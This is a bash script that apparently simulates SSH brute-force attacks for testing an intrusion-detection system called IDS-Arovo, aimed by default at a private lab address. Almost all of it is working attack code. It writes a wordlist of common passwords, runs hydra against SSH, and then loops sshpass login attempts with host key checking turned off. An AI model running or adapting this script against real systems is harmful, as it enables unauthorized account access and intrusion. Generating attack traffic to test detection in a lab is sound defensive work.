#!/bin/bash
# =============================================================
# IDS-Arovo: SSH Brute Force Attack Script
# Uses hydra or manual SSH to simulate brute force attacks
# =============================================================

TARGET="${1:-192.168.56.10}"
USERNAME="${2:-testuser}"
echo ""
echo "╔════════════════════════════════════════════╗"
echo "║  🔨 IDS-Arovo: SSH Brute Force Attack      ║"
echo "╠════════════════════════════════════════════╣"
echo "║  Target: $TARGET                      ║"
echo "║  User:   $USERNAME                       ║"
echo "╚════════════════════════════════════════════╝"
echo ""

# Create wordlist
WORDLIST="/tmp/ids_brute_wordlist.txt"
cat > $WORDLIST << 'EOF'
admin
password
123456
password1
letmein
qwerty
abc123
admin123
root
toor
test
password123
master
dragon
monkey
shadow
login
welcome
654321
iloveyou
passw0rd
sunshine
trustno1
batman
access
hello
EOF

echo "[*] Wordlist created with $(wc -l < $WORDLIST) passwords"
echo ""

# Check if hydra is installed
if command -v hydra &> /dev/null; then
    echo "[1/2] 🔨 Running Hydra SSH brute force..."
    echo "─────────────────────────────────"
    hydra -l $USERNAME -P $WORDLIST ssh://$TARGET -t 4 -V -f 2>&1 | head -50
    echo ""
else
    echo "[!] Hydra not installed. Using manual SSH attempts..."
    echo "[!] Install hydra: sudo apt-get install hydra"
    echo ""
fi

echo "[2/2] 🔨 Manual SSH brute force (sshpass)..."
echo "─────────────────────────────────"

if ! command -v sshpass &> /dev/null; then
    echo "[!] Installing sshpass..."
    sudo apt-get install -y sshpass 2>/dev/null
fi

if command -v sshpass &> /dev/null; then
    ATTEMPT=0
    while IFS= read -r pass; do
        ATTEMPT=$((ATTEMPT + 1))
        echo "  [Attempt $ATTEMPT] Trying: $USERNAME:$pass"
        sshpass -p "$pass" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 \
            $USERNAME@$TARGET "echo 'SUCCESS: Logged in!'" 2>/dev/null
        if [ $? -eq 0 ]; then
            echo ""
            echo "  ✅ Password found: $pass"
            break
        fi
        sleep 0.5
    done < $WORDLIST
else
    echo "[!] sshpass not available. Attempting with expect-like approach..."
    for pass in admin password 123456 password1 letmein qwerty root test; do
        echo "  [*] Trying: $USERNAME:$pass"
        timeout 3 ssh -o StrictHostKeyChecking=no -o BatchMode=yes \
            $USERNAME@$TARGET "exit" 2>/dev/null
        sleep 0.5
    done
fi

echo ""
echo "═════════════════════════════════"
echo "✅ Brute Force attack complete!"
echo "═════════════════════════════════"

# Cleanup
rm -f $WORDLIST
